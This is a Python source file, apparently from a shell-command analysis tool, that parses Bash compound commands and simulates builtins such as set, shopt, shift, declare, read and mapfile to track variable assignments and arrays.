    kind = tokens[index]
    if depth >= 64:
        return None
    index += 1
    cond, index = _parse_list(
        tokens,
        index,
        braces,
        literals,
        depth + 1,
        closing,
        terminators=frozenset({"do", "done"}),
        strict=strict,
    )
    if index >= len(tokens) or tokens[index] != "do":
        return None
    index += 1
    body, index = _parse_list(
        tokens,
        index,
        braces,
        literals,
        depth + 1,
        closing,
        terminators=frozenset({"done"}),
        strict=strict,
    )
    if (
        index >= len(tokens)
        or tokens[index] != "done"
        or (strict and not (cond and body))
    ):
        return None
    index += 1
    redirects, index = _take_trailing_redirects(tokens, index, literals, closing)
    return _Piece(kind, [], body, clauses=[(cond, [])], redirects=redirects), index


def _parse_for_piece(
    tokens: list[str],
    index: int,
    depth: int,
    braces: dict[str, str],
    literals: dict[str, str],
    closing: str,
    *,
    strict: bool = False,
) -> tuple[_Piece, int] | None:
    if depth >= 64 or index + 1 >= len(tokens):
        return None
    select = tokens[index] == "select"
    loop_name = tokens[index + 1]
    index += 2
    # ``for NAME newline_list in`` and ``... ; newline_list do`` are both valid.
    while index < len(tokens) and tokens[index] == "\n":
        index += 1
    saw_in = False
    words: list[str] = []
    if index < len(tokens) and tokens[index] == "in":
        saw_in = True
        index += 1
        while index < len(tokens) and tokens[index] not in (
            _LIST_END if strict else _LIST_END | {"do", "done"}
        ):
            words.append(tokens[index])
            index += 1
    # ``for NAME; do`` iterates the positional parameters.
    if index < len(tokens) and tokens[index] in {";", "\n"}:
        index += 1
    while index < len(tokens) and tokens[index] == "\n":
        index += 1
    if index >= len(tokens) or tokens[index] != "do":
        return None
    index += 1
    body, index = _parse_list(
        tokens,
        index,
        braces,
        literals,
        depth + 1,
        closing,
        terminators=frozenset({"done"}),
        strict=strict,
    )
    if index >= len(tokens) or tokens[index] != "done" or (strict and not body):
        return None
    index += 1
    redirects, index = _take_trailing_redirects(tokens, index, literals, closing)
    piece = _Piece("for", words, body, saw_in=saw_in, redirects=redirects)
    piece.loop_name, piece.select = loop_name, select
    return piece, index


def _parse_case_piece(
    tokens: list[str],
    index: int,
    depth: int,
    braces: dict[str, str],
    literals: dict[str, str],
    closing: str,
    *,
    strict: bool = False,
) -> tuple[_Piece, int] | None:
    if depth >= 64 or index + 1 >= len(tokens):
        return None
    subject = tokens[index + 1]
    index += 2
    # The grammar is ``case WORD newline_list in``.
    while index < len(tokens) and tokens[index] == "\n":
        index += 1
    if index < len(tokens) and tokens[index] == "in":
        index += 1
    elif strict or index >= len(tokens) or tokens[index] != "esac":
        return None
    arms: list[tuple[list[str], list[tuple[str, _Pipeline]], str]] = []
    while index < len(tokens) and tokens[index] != "esac":
        if tokens[index] in {"\n", ";"}:
            index += 1
            continue
        patterns: list[str] = []
        while index < len(tokens) and tokens[index] not in {")", "esac"}:
            if tokens[index] != "|":
                patterns.append(tokens[index])
            index += 1
        if index >= len(tokens) or tokens[index] != ")":
            return None
        index += 1
        body, index = _parse_list(
            tokens,
            index,
            braces,
            literals,
            depth + 1,
            closing,
            terminators=_CASE_TERMINATORS | {"esac"},
            strict=strict,
        )
        term = ";;"
        if index < len(tokens) and tokens[index] in _CASE_TERMINATORS:
            term = tokens[index]
            index += 1
        arms.append((patterns, body, term))
    if index >= len(tokens) or tokens[index] != "esac":
        return None
    index += 1
    redirects, index = _take_trailing_redirects(tokens, index, literals, closing)
    return _Piece("case", [subject], patterns=arms, redirects=redirects), index


_COMPOUND_PARSERS = {
    "if": _parse_if_piece,
    "while": _parse_loop_piece,
    "until": _parse_loop_piece,
    "for": _parse_for_piece,
    # ``select NAME in WORDS; do ...; done`` has the ``for`` grammar. Its body
    # runs once a selection is read, so it is walked like a ``for`` body.
    "select": _parse_for_piece,
    "case": _parse_case_piece,
}


class _InvalidShellSyntax(ValueError):
    """The token stream contains a shell syntax error."""


def _parse_pipeline(
    tokens: list[str],
    index: int,
    depth: int,
    braces: dict[str, str],
    literals: dict[str, str],
    closing: str,
    terminators: frozenset[str] = frozenset(),
    *,
    strict: bool = False,
) -> tuple[_Pipeline, int]:
    pieces: list[_Piece] = []
    index, negated = _pipeline_prefix(tokens, index, literals)
    while index < len(tokens):
        index = _skip_timing_prefix(tokens, index, literals)
        token = tokens[index]
        if token in _LIST_END | {")", closing} | terminators:
            break
        if token in _PIPES:
            if strict and (
                not pieces
                or index + 1 == len(tokens)
                or tokens[index + 1]
                in _LIST_END | _PIPES | {")", closing} | terminators
            ):
                raise _InvalidShellSyntax(token)
            if pieces:
                pieces[-1].pipe_stderr = token == "|&"
            index += 1
            continue
        if token == "coproc":
            index += 1
            continue
        if token == "[[":
            conditional = _parse_conditional_piece(
                tokens, index, literals, closing, strict=strict
            )
            if conditional is not None:
                piece, index = conditional
                pieces.append(piece)
                continue
        parsed_arithmetic = _parse_arithmetic_piece(tokens, index, literals, closing)
        if parsed_arithmetic is not None:
            piece, index = parsed_arithmetic
            pieces.append(piece)
            continue
        if (
            token == "function"
            or not _ASSIGN_WORD.fullmatch(token)
            and tokens[index + 1 : index + 2] == ["()"]
            or tokens[index + 1 : index + 3] == ["(", ")"]
            and not _ASSIGN_WORD.fullmatch(token)
        ):
            parsed_fn = _parse_function_piece(
                tokens,
                index,
                depth,
                braces,
                literals,
                closing,
                strict=strict,
                terminators=terminators,
            )
            if parsed_fn is not None:
                piece, index = parsed_fn
                pieces.append(piece)
                continue
        parser = _COMPOUND_PARSERS.get(token)
        if parser is not None:
            parsed = parser(
                tokens, index, depth, braces, literals, closing, strict=strict
            )
            if parsed is not None:
                piece, index = parsed
                pieces.append(piece)
                continue
            if strict:
                raise _InvalidShellSyntax(token)
        if strict and token in {
            "then",
            "elif",
            "else",
            "fi",
            "do",
            "done",
            "esac",
            _close_brace(braces),
        }:
            raise _InvalidShellSyntax(token)
        brace_group = token == _open_brace(braces)
        if token == "(" or brace_group:
            end = _close_brace(braces) if brace_group else ")"
            if depth >= 64:
                balance = 1
                index += 1
                while index < len(tokens) and balance:
                    balance += (tokens[index] == token) - (tokens[index] == end)
                    index += 1
                continue
            body, index = _parse_list(
                tokens, index + 1, braces, literals, depth + 1, end, strict=strict
            )
            if index < len(tokens) and tokens[index] == end:
                index += 1
            elif strict:
                raise _InvalidShellSyntax(end)
            if strict and not body:
                raise _InvalidShellSyntax(end)
            redirects, index = _take_trailing_redirects(
                tokens, index, literals, closing
            )
            pieces.append(_Piece("brace" if brace_group else "sub", redirects, body))
            continue
        words: list[str] = []
        # A reserved word such as ``esac``, ``fi``, ``done``, or ``else`` ends
        # the list only in command position. As an argument it is a word.
        while (
            index < len(tokens)
            and tokens[index] not in _WORD_STOP
            and (
                tokens[index] not in terminators
                or words
                and tokens[index] not in _CASE_TERMINATORS
            )
        ):
            array = _take_array_assignment(tokens, index, literals, strict=strict)
            if array is None:
                words.append(tokens[index])
                index += 1
            else:
                word, index = array
                words.append(word)
        if words:
            if strict:
                source = iter(words)
                for word in source:
                    if _is_redirect(word, literals):
                        target = next(source, None)
                        if target is None or _is_redirect(target, literals):
                            raise _InvalidShellSyntax(word)
            pieces.append(_Piece("cmd", words, []))
    return _Pipeline(pieces, negated), index


def _parse_list(
    tokens: list[str],
    index: int,
    braces: dict[str, str],
    literals: dict[str, str],
    depth: int = 0,
    closing: str = ")",
    terminators: frozenset[str] = frozenset(),
    *,
    strict: bool = False,
) -> tuple[list[tuple[str, _Pipeline]], int]:
    """Commands with the operator that terminates each one (``;``, ``&&``, ``||``)."""
    items: list[tuple[str, _Pipeline]] = []
    while index < len(tokens):
        if (
            tokens[index] == ")"
            or tokens[index] == closing
            or tokens[index] in terminators
        ):
            break
        pipeline, index = _parse_pipeline(
            tokens, index, depth, braces, literals, closing, terminators, strict=strict
        )
        if not pipeline.pieces:
            if index < len(tokens) and tokens[index] in _LIST_END:
                if strict and tokens[index] != "\n":
                    raise _InvalidShellSyntax(tokens[index])
                index += 1
                continue
            break
        term = ";"
        if index < len(tokens) and tokens[index] in _LIST_END:
            term = tokens[index]
            index += 1
        items.append((term, pipeline))
    if strict and items and items[-1][0] in {"&&", "||"}:
        raise _InvalidShellSyntax(items[-1][0])
    return items, index


def _operand_success(arguments: list[str], previous: bool) -> bool:
    """Success bit of an ``exit`` operand list. A bad operand is failure.

    One leading ``--`` is skipped. An in-range status with a further argument
    is still that explicit status's failure when the extra word is present,
    and the caller always ends the shell. The numeric rules match Bash 5.2's
    signed 64-bit check before reduction to eight bits.
    """
    if arguments[:1] == ["--"]:
        arguments = arguments[1:]
    if not arguments:
        return previous
    number = re.fullmatch(r"([+-]?)0*([0-9]{1,19})", arguments[0])
    status = int(number[1] + number[2]) if number else None
    if status is None or not -(2**63) <= status < 2**63 or len(arguments) > 1:
        return False
    return status % 256 == 0


def _note_hash(builtin: list[str], dirs: "_Dirs") -> None:
    """Track ``hash -p PATH NAME...``, ``hash -d NAME...`` and ``hash -r``."""
    arguments = [builtin[i] for i in _argument_indexes(builtin, {})][1:]
    if arguments[:1] == ["-r"]:
        dirs.hashed.clear()
    elif arguments[:1] == ["-d"]:
        for name in arguments[1:]:
            dirs.hashed.pop(name, None)
    elif len(arguments) >= 3 and arguments[0] == "-p":
        path = arguments[1]
        if path and _NON_LITERAL.isdisjoint(path):
            for name in arguments[2:]:
                if name and "/" not in name and _NON_LITERAL.isdisjoint(name):
                    dirs.hashed[name] = path


def _command_succeeds(invoked: list[str], builtin: list[str], dirs: "_Dirs") -> bool:
    if builtin[:1] == ["command"]:
        lookup = _shell_wrapper_args(builtin)
        if lookup is not None:
            arguments, options = lookup
            if options.keys() & {"-v", "-V"}:
                return any(
                    _command_lookup(argument, dirs.cwd) for argument in arguments
                )
    if builtin[:1] == ["hash"]:
        _note_hash(builtin, dirs)
        return True
    if builtin[:1] in (["let"], ["set"], ["shift"], ["shopt"]):
        arguments = [builtin[i] for i in _argument_indexes(builtin, {})][1:]
        if builtin[0] == "let":
            return _arithmetic_succeeds(arguments, dirs, literal=True)
        if builtin[0] == "set":
            return _apply_set_options(arguments, dirs)
        if builtin[0] == "shift":
            return _apply_shift(arguments, dirs)
        return _apply_shopt_options(arguments, dirs)
    if builtin and builtin[0] in {
        "declare",
        "export",
        "local",
        "readonly",
        "typeset",
        "unset",
    }:
        return _note_variable_attributes(builtin, dirs)
    if not invoked:
        return True
    program = posixpath.basename(invoked[0]).lower()
    return program != "false"


def _apply_shopt_options(arguments: list[str], dirs: "_Dirs") -> bool:
    parsed = _wrapper_options(
        ["shopt", *arguments],
        dict.fromkeys(("-s", "-u", "-p", "-q", "-o"), False),
    )
    if parsed is None:
        return False
    index, flags = parsed
    enable, disable = "-s" in flags, "-u" in flags
    if enable and disable:
        return False
    shell_options = "-o" in flags
    valid = _BASH_SET_OPTIONS if shell_options else _BASH_SHOPT_OPTIONS
    settings = dirs.set_options if shell_options else dirs.shopt_options
    ok = True
    for name in arguments[index - 1 :]:
        if name not in valid:
            ok = False
        elif shell_options and name in _TRACKED_SET_OPTIONS:
            if enable or disable:
                setattr(dirs, name, enable)
            else:
                ok &= bool(getattr(dirs, name))
        elif enable:
            settings.add(name)
        elif disable:
            settings.discard(name)
        else:
            ok &= name in settings
    return ok


def _note_variable_attributes(builtin: list[str], dirs: "_Dirs") -> bool:
    words = [builtin[i] for i in _argument_indexes(builtin, {})]
    program = words[0]
    ok = True
    if program == "unset":
        parsed = _wrapper_options(words, dict.fromkeys(("-f", "-n", "-v"), False))
        if parsed is not None and "-f" not in parsed[1]:
            for word in words[parsed[0] :]:
                destination = _READ_DESTINATION.fullmatch(word)
                if destination is None:
                    continue
                name = destination[1]
                if "-n" not in parsed[1]:
                    name = dirs.reference_name(name)
                scope = dirs.variable_scope(name)
                if scope.get(name, _VariableAttributes()).readonly:
                    ok = False
                elif destination[2] is None:
                    if scope is dirs.variables:
                        scope.pop(name, None)
                    else:
                        scope[name] = _VariableAttributes()
                    dirs.associative_arrays.discard(name)
        return ok
    flags = {"readonly": "aAfp", "export": "fnp"}.get(program, "aAfFgIilnprtux")
    parsed = _wrapper_options(
        words, dict.fromkeys(("-" + flag for flag in flags), False)
    )
    if parsed is None:
        return True
    index, options = parsed
    if options.keys() & {"-f", "-F"} or (
        "-p" in options and program not in {"readonly", "export"}
    ):
        return True
    if program == "local" and not dirs.in_function:
        return True
    readonly = program == "readonly" or "-r" in options
    for word in words[index:]:
        name, equals, value = word.partition("=")
        name = name.removesuffix("+")
        destination = _READ_DESTINATION.fullmatch(name)
        if destination is not None and destination[2] is not None:
            if program in {"readonly", "export"}:
                ok = False
                continue
            name = destination[1]
        if not _VARIABLE_NAME.fullmatch(name):
            continue
        if program == "export":
            if equals and dirs.is_readonly(name):
                ok = False
            continue
        if dirs.local_variables and program != "readonly" and "-g" not in options:
            scope = dirs.local_variables[-1]
            if dirs.variables.get(name, _VariableAttributes()).readonly:
                ok = False
                continue
            if name not in scope:
                inherit = "-I" in options or "localvar_inherit" in dirs.shopt_options
                scope[name] = _VariableAttributes(
                    readonly=inherit and dirs.variable_attributes(name).readonly
                )
        else:
            if "-n" not in options:
                name = dirs.reference_name(name)
            scope = dirs.variables if "-g" in options else dirs.variable_scope(name)
        attributes = scope.get(name, _VariableAttributes())
        if attributes.readonly and (equals or "-n" in options):
            ok = False
            continue
        reference = attributes.reference
        if "-n" in options and equals:
            reference = value if _VARIABLE_NAME.fullmatch(value) else None
        scope[name] = _VariableAttributes(attributes.readonly or readonly, reference)
        if "-A" in options:
            dirs.associative_arrays.add(name)
    return ok


def _short_shell_flags(option: str) -> str:
    if re.fullmatch(r"[-+][a-zA-Z]+", option):
        return option[1:]
    return ""


def _apply_bash_flags(
    option: str, args: Iterator[str], settings: dict[str, bool], *, startup: bool
) -> bool:
    flags = _short_shell_flags(option)
    allowed = _BASH_SET_FLAGS | (set("oilrsDcO") if startup else {"o"})
    if not flags or not allowed.issuperset(flags):
        # Bash rolls back option flags on an invalid flag letter.
        settings.pop("noexec", None)
        return False
    enabled = option.startswith("-")
    for flag in flags:
        if flag in {"o", "O"} and (startup or flag == "o"):
            name = next(args, None)
            valid = _BASH_SHOPT_OPTIONS if flag == "O" else _BASH_SET_OPTIONS
            if name is not None:
                if name not in valid:
                    return False
                settings[name] = enabled
        else:
            if flag == "D":
                settings["dump_strings"] = True
            name = {
                "a": "allexport",
                "b": "notify",
                "e": "errexit",
                "f": "noglob",
                "h": "hashall",
                "k": "keyword",
                "m": "monitor",
                "n": "noexec",
                "p": "privileged",
                "s": "stdin",
                "t": "onecmd",
                "u": "nounset",
                "v": "verbose",
                "x": "xtrace",
                "B": "braceexpand",
                "C": "noclobber",
                "E": "errtrace",
                "H": "histexpand",
                "P": "physical",
                "T": "functrace",
                "c": "command",
            }.get(flag)
            if name is not None:
                settings[name] = enabled
    return True


def _apply_set_options(arguments: list[str], dirs: "_Dirs") -> bool:
    """Apply ``set`` options, then bind any remaining words to ``$1``...

    ``set --`` with no words clears the parameters, ``set -`` with no words
    keeps them, and a lone ``+`` is an empty option group, as in Bash.
    """
    settings: dict[str, bool] = {}
    args = iter(arguments)
    ok = True
    positional: list[str] | None = None
    for option in args:
        if option in {"--", "-"}:
            rest = list(args)
            if option == "--" or rest:
                positional = rest
            break
        if not option.startswith(("-", "+")):
            positional = [option, *args]
            break
        if option == "+":
            continue
        if not _apply_bash_flags(option, args, settings, startup=False):
            ok = False
            break
    _apply_option_settings(dirs, settings)
    if ok and positional is not None:
        dirs.positional = [_positional_word(word) for word in positional]
    return ok


def _apply_shift(arguments: list[str], dirs: "_Dirs") -> bool:
    """``shift [N]`` drops the first N known positional parameters."""
    if arguments[:1] == ["--"]:
        arguments = arguments[1:]
    values = dirs.positional
    if values is None or len(arguments) > 1:
        return True
    operand = arguments[0] if arguments else "1"
    if re.fullmatch(r"[+-]?[0-9]+", operand) is None:
        if _NON_LITERAL.isdisjoint(operand):
            return False
        dirs.positional = None
        return True
    count = int(operand)
    known = next(
        (i for i, value in enumerate(values) if not _NON_LITERAL.isdisjoint(value)),
        len(values),
    )
    if count > known:
        # An unknown word may be several fields, so the rest is unknown.
        if known < len(values):
            dirs.positional = None
            return True
    if count < 0 or count > len(values):
        return False
    dirs.positional = values[count:]
    return True


def _apply_option_settings(dirs: "_Dirs", settings: dict[str, bool]) -> None:
    for name, enabled in settings.items():
        if name in _TRACKED_SET_OPTIONS:
            setattr(dirs, name, enabled)
        elif name in _BASH_SET_OPTIONS:
            (dirs.set_options.add if enabled else dirs.set_options.discard)(name)
        elif name in _BASH_SHOPT_OPTIONS:
            (dirs.shopt_options.add if enabled else dirs.shopt_options.discard)(name)


def _pipeline_status(last: bool, all_ok: bool, pipefail: bool, negated: bool) -> bool:
    return (all_ok if pipefail else last) != negated


def _absorb_words(
    words: list[str],
    known: _Assignments,
    literals: dict[str, str],
    dirs: "_Dirs | None" = None,
) -> None:
    """Persist shell assignments into ``known``.

    With ``dirs``, a value also expands its known ``$N`` parameters.
    """
    _absorb_assign_defaults(words, known, literals)
    index = 0
    arguments = list(_argument_indexes(words, literals))
    cursor = 0
    while cursor < len(arguments) and _ASSIGN_WORD.fullmatch(words[arguments[cursor]]):
        cursor += 1
    start = arguments[cursor] if cursor < len(arguments) else len(words)
    program = posixpath.basename(words[start]).lower() if start < len(words) else ""
    while program in {"builtin", "command"} and words[start : start + 1] == [program]:
        wrapper = program
        cursor += 1
        if wrapper == "command":
            while (
                cursor < len(arguments)
                and literals.get(words[arguments[cursor]], words[arguments[cursor]])
                == "-p"
            ):
                cursor += 1
        if cursor < len(arguments) and words[arguments[cursor]] == "--":
            cursor += 1
        start = arguments[cursor] if cursor < len(arguments) else len(words)
        program = words[start] if start < len(words) else ""
    if program == "local" and (dirs is None or not dirs.in_function):
        # Outside a function ``local`` is an error and binds nothing.
        return
    if program in {"printf", "read", "mapfile", "readarray", "getopts"} and words[
        start : start + 1
    ] == [program]:
        binding = (
            None
            if program == "getopts"
            else _builtin_binding(
                program, words, start, arguments[cursor + 1 :], literals
            )
        )
        if binding is not None:
            if program in {"mapfile", "readarray"}:
                _bind_array(known, binding[0], [(None, binding[1])])
            else:
                known[binding[0]] = binding[1]
        else:
            # The builtin still assigns its names, to a value not known here.
            operands = [
                _restore_shell_word(words[i], literals) for i in arguments[cursor + 1 :]
            ]
            for name in _builtin_targets(program, operands):
                _forget_binding(known, name)
        return
    if words[start : start + 1] == ["unset"]:
        names = [
            _restore_shell_word(words[i], literals) for i in arguments[cursor + 1 :]
        ]
        if names[:1] == ["-v"]:
            names = names[1:]
        if names[:1] == ["--"]:
            names = names[1:]
        elif names and names[0].startswith("-"):
            return
        for name in names:
            if _VARIABLE_NAME.fullmatch(name):
                known[name] = None
                for element in _array_elements(name, known):
                    del known[element]
        return
    if program in {"export", "declare", "typeset", "readonly", "local"}:
        words = [words[i] for i in arguments[cursor + 1 :]]
        while index < len(words) and words[index].startswith("-"):
            index += 1
    else:
        assignments: list[str] = []
        tokens = iter(words)
        for word in tokens:
            if _is_redirect(word, literals):
                if next(tokens, None) is None:
                    return
            elif _ASSIGN_WORD.fullmatch(word) or _ELEMENT_WORD.fullmatch(word):
                assignments.append(word)
            else:
                return
        words = assignments
    for word in words[index:]:
        indexed = _ELEMENT_WORD.fullmatch(word)
        match = _ASSIGN_WORD.fullmatch(word)
        if match is None and indexed is None:
            if program == "export" and _VARIABLE_NAME.fullmatch(word):
                continue
            if program == "local" and _VARIABLE_NAME.fullmatch(word):
                # A new local starts unset unless it inherits the caller's value.
                assert dirs is not None
                scope = dirs.local_variables[-1] if dirs.local_variables else {}
                if word not in scope and "localvar_inherit" not in dirs.shopt_options:
                    _forget_binding(known, word)
                    known[word] = None
                continue
            break
        if match is not None:
            name, operator, value = match.groups()
        else:
            assert indexed is not None
            name, operator, value = indexed[1], f"[{int(indexed[2])}]", indexed[3]
        raw = (
            _expand_names(value, known)
            if dirs is None
            else _expand_with_positional(value, known, dirs)
        )
        compound = raw.startswith("(") and raw.endswith(")") and indexed is None
        if "$" in raw or "`" in raw or any(_word_substitutions([raw], literals)):
            stale = [f"{name}{operator}"] if indexed else _array_elements(name, known)
            for key in stale:
                known.pop(key, None)
            if indexed or compound:
                # An unknown element: ``${name[@]}`` no longer has a literal list.
                known[f"{name}{_PARTIAL_ARRAY}"] = None
            if operator in {"=", "[0]"} or (operator == "+=" and not compound):
                # ``$name`` is element 0, whose new value is unknown: the old
                # literal no longer holds.
                known.pop(name, None)
            continue
        if compound:
            items = _compound_items(word, raw, known, literals, dirs)
            if items is not None and not any(
                _ARRAY_GLOB.intersection(item) for _key, item in items
            ):
                _bind_array(known, name, items, append=operator == "+=")
            elif operator == "+=":
                known[f"{name}{_PARTIAL_ARRAY}"] = None
            else:
                known.pop(name, None)
                for key in _array_elements(name, known):
                    del known[key]
            continue
        if indexed is not None:
            known[f"{name}{operator}"] = _restore_shell_word(raw, literals)
            if operator == "[0]":
                known[name] = known[f"{name}[0]"]
            continue
        prefix = (known.get(name) or "") if operator == "+=" else ""
        known[name] = prefix + _restore_shell_word(raw, literals)
        if f"{name}[0]" in known:
            known[f"{name}[0]"] = known[name]


# ``=`` is hidden inside double quotes, as entry 1 of the protected characters.
_ASSIGN_DEFAULT = re.compile(r"\$\{([A-Za-z_][A-Za-z0-9_]*)(:?)(?:=|\0literal_*1\0)")


def _absorb_assign_defaults(
    words: list[str], known: _Assignments, literals: dict[str, str]
) -> None:
    """Bind ``${name:=word}`` / ``${name=word}`` as Bash does when it expands.

    Only top-level expansions outside single quotes assign. A name absent
    from the table is treated as unset, as ``_expand_default`` does. A word
    that is not a plain literal leaves the name unknown.
    """
    for word in words:
        word = _QUOTED_BRACE.sub(r"\1", word)
        if "${" not in word:
            continue
        index = 0
        single = double = False
        while index < len(word):
            char = word[index]
            if single:
                single = char != "'"
            elif char == "\\":
                index += 1
            elif char == "'" and not double:
                single = True
            elif char == '"':
                double = not double
            elif (parameter := _ASSIGN_DEFAULT.match(word, index)) is not None:
                end = _parameter_end(word, parameter.end(), '"' if double else "")
                if end is None:
                    break
                text = word[parameter.end() : end - 1]
                _assign_default(parameter[1], bool(parameter[2]), text, known, literals)
                index = end
                continue
            elif word.startswith("${", index):
                end = _parameter_end(word, index + 2, '"' if double else "")
                if end is None:
                    break
                index = end
                continue
            index += 1


def _assign_default(
    name: str, colon: bool, text: str, known: _Assignments, literals: dict[str, str]
) -> None:
    binding = known.get(name)
    if binding or (binding == "" and not colon):
        return
    value = _expand_names(text, known)
    if any(char in value for char in "$`'\"\\") or any(
        _word_substitutions([value], literals)
    ):
        known.pop(name, None)
        for key in _array_elements(name, known):
            del known[key]
        return
    known[name] = _restore_shell_word(value, literals)
    if f"{name}[0]" in known:
        known[f"{name}[0]"] = known[name]


def _forget_binding(known: _Assignments, name: str) -> None:
    """Drop ``name`` and its elements: it now holds a value not known here."""
    if not _VARIABLE_NAME.fullmatch(name):
        return
    known.pop(name, None)
    for key in _array_elements(name, known):
        del known[key]


# Options of ``read`` and ``mapfile`` that take a value, glued or as the next word.
_READ_VALUE_OPTIONS = frozenset("adinNptu")
_MAPFILE_VALUE_OPTIONS = frozenset("dnOsuCc")


def _builtin_targets(program: str, operands: list[str]) -> list[str]:
    """Names ``read``, ``mapfile``, ``printf -v``, or ``getopts`` assigns."""
    if program == "getopts":
        return [*operands[1:2], "OPTARG", "OPTIND"]
    if program == "printf":
        if operands[:1] == ["-v"]:
            return operands[1:2]
        if operands[:1] and operands[0].startswith("-v"):
            return [operands[0][2:]]
        return []
    takes_value = _READ_VALUE_OPTIONS if program == "read" else _MAPFILE_VALUE_OPTIONS
    arrays: list[str] = []
    index = 0
    while index < len(operands):
        option = operands[index]
        if option == "--":
            index += 1
            break
        if not option.startswith("-") or option == "-":
            break
        for position, flag in enumerate(option[1:], 1):
            if flag in takes_value:
                value = option[position + 1 :]
                if not value and index + 1 < len(operands):
                    index += 1
                    value = operands[index]
                if flag == "a" and program == "read":
                    arrays.append(value)
                break
        index += 1
    names = operands[index:]
    if program == "read":
        # ``-a NAME`` takes every word, and no name at all means ``REPLY``.
        return arrays or names or ["REPLY"]
    return names[:1] or ["MAPFILE"]


def _bind_array(
    known: _Assignments,
    name: str,
    items: list[tuple[int | None, str]],
    *,
    append: bool = False,
) -> None:
    """Record a literal indexed array: ``$name`` is element 0.

    Each item is ``(index, value)``. An item without an index goes after the
    previous one, as in ``x=(a [5]=b c)``, which sets 0, 5, and 6. ``append``
    is ``name+=(...)``: it starts after the highest index, and a scalar is
    element 0.
    """
    position = 0
    if append:
        indexes = _array_indexes(name, known)
        if indexes:
            position = max(indexes) + 1
        elif known.get(name) is not None:
            known[f"{name}[0]"] = known[name]
            position = 1
    else:
        for key in _array_elements(name, known):
            del known[key]
    for index, item in items:
        position = position if index is None else index
        known[f"{name}[{position}]"] = item
        position += 1
    if f"{name}[0]" in known:
        known[name] = known[f"{name}[0]"]
    elif not append:
        # Without element 0, ``$name`` is unset and ``"${name[@]}"`` may be empty.
        known[name] = None


# ``[N]=value`` inside ``name=(...)``. A leading zero is octal in Bash.
_COMPOUND_KEY = re.compile(r"\[(0|[1-9][0-9]*)\]=(.*)\Z", re.DOTALL)


def _compound_items(
    word: str,
    raw: str,
    known: _Assignments,
    literals: dict[str, str],
    dirs: "_Dirs | None",
) -> list[tuple[int | None, str]] | None:
    """The ``(index, value)`` elements of ``name=(...)``, or None when unknown.

    A lexed element is one value, even with a quoted space or when empty.
    An unquoted expansion in an element splits on whitespace, and an empty
    one is dropped. Any other subscript, such as ``[i]=`` or ``[0]+=``, is
    unknown.
    """
    elements = word.elements if isinstance(word, _ArrayAssignment) else None
    if elements is None:
        return [
            (None, _restore_shell_word(item, literals)) for item in raw[1:-1].split()
        ]
    items: list[tuple[int | None, str]] = []
    for element in elements:
        index: int | None = None
        if element.startswith("["):
            keyed = _COMPOUND_KEY.match(element)
            if keyed is None:
                return None
            index, element = int(keyed[1]), keyed[2]
        value = (
            _expand_names(element, known)
            if dirs is None
            else _expand_with_positional(element, known, dirs)
        )
        if value == element or index is not None:
            items.append((index, _restore_shell_word(value, literals)))
        else:
            items.extend(
                (None, _restore_shell_word(part, literals)) for part in value.split()
            )
    return items


def _builtin_binding(
    program: str,
    words: list[str],
    start: int,
    operand_indexes: list[int],
    literals: dict[str, str],
) -> tuple[str, str] | None:
    """Bind ``printf -v NAME FORMAT`` and ``read NAME <<< WORD`` literal values.

    Only formats Bash prints verbatim (no ``%`` or ``\\``, or ``%s`` with one
    argument) and a single ``read`` name, which receives the whole line with
    surrounding IFS whitespace trimmed, are folded.
    """
    raw = [words[i] for i in operand_indexes]
    newline = ""
    if program == "printf":
        if len(raw) < 3 or raw[0] != "-v":
            return None
        name, value_words = raw[1], raw[2:]
        fmt = _restore_shell_word(value_words[0], literals)
        if fmt == "%s" and len(value_words) == 2:
            value_word = value_words[1]
        elif len(value_words) == 1 and "%" not in fmt and "\\" not in fmt:
            value_word = value_words[0]
        else:
            return None
    else:
        raw_only = False
        if program in {"mapfile", "readarray"}:
            # Without ``-t`` the element keeps the line's newline.
            if raw[:1] == ["-t"]:
                raw = raw[1:]
            else:
                newline = "\n"
            raw_only = True
        while raw[:1] == ["-r"] and program == "read":
            raw_only, raw = True, raw[1:]
        if raw[:1] == ["--"]:
            raw = raw[1:]
        if len(raw) != 1:
            return None
        name = raw[0]
        redirect = [i for i in range(start, len(words) - 1) if words[i] == "<<<"]
        if len(redirect) != 1:
            return None
        value_word = words[redirect[0] + 1]
        if not raw_only and "\\" in _restore_shell_word(value_word, literals):
            return None
    if (
        not _VARIABLE_NAME.fullmatch(name)
        or "$" in value_word
        or "`" in value_word
        or any(_word_substitutions([value_word], literals))
    ):
        return None
    value = _restore_shell_word(value_word, literals)
    if program == "read":
        value = value.strip(" \t\n")
    elif program != "printf" and "\n" in value:
        return None
    return name, value + newline


def _replace_names(value: str, assignments: _Assignments) -> str:
    if "$" not in value:
        return value
    value = _expand_parameter_operators(value, assignments)
    if not assignments or "$" not in value:
        return value
    parts: list[str] = []
    index = 0
    length = len(value)
    single = False
    double = False
    while index < length:
        char = value[index]
        if single:
            parts.append(char)
            if char == "'":
                single = False
            index += 1
            continue
        if char == "\\" and not double:
            parts.append(value[index : index + 2])
            index += 2
            continue
        if char == "'" and not double:
            single = True
            parts.append(char)
            index += 1
            continue
        if char == '"':
            double = not double
            parts.append(char)
            index += 1
            continue
        if char == "$":
            match = _SHELL_NAME.match(value, index)
            if match is not None:
                name = match.group(1) or match.group(2)
                if name in assignments:
                    parts.append(assignments[name] or "")
                    index = match.end()
                    continue
        parts.append(char)
        index += 1
    return "".join(parts)


def _substitute_assignments(value: str) -> str:
    return _replace_names(value, _known_assignments())


def _mask_process_substitutions(value: str) -> str:
    """Hide unquoted process substitutions so they stay within their word.

    Quoted `$(cat ...)` stays quoted, and unquoted `$(...)` stays unmasked:
    the parenthesis split is what exposes `$(/bin/cat)`.
    """
    parts: list[str] = []
    index = 0
    length = len(value)
    single = False
    double = False
    word_start = True
    while index < length:
        char = value[index]
        if single:
            parts.append(char)
            if char == "'":
                single = False
            index += 1
            continue
        if (
            char == "\\"
            and index + 1 < length
            and (not double or value[index + 1] in '\\"\n')
        ):
            parts.append(value[index : index + 2])
            if value[index + 1] != "\n":
                word_start = False
            index += 2
            continue
        if char == "'" and not double:
            single = True
            word_start = False
            parts.append(char)
            index += 1
            continue
        if char == '"':
            double = not double
            word_start = False
            parts.append(char)
            index += 1
            continue
        if char == "#" and not double and word_start:
            end = value.find("\n", index)
            if end == -1:
                end = length
            parts.append(value[index:end])
            index = end
            continue
        if not double and value.startswith(("<(", ">("), index):
            parts.append("__procsub__")
            word_start = False
            index = _balanced_paren(value, index + 1) or length
            continue
        parts.append(char)
        word_start = not double and char in _SHELL_WORD_BREAKS
        index += 1
    return "".join(parts)


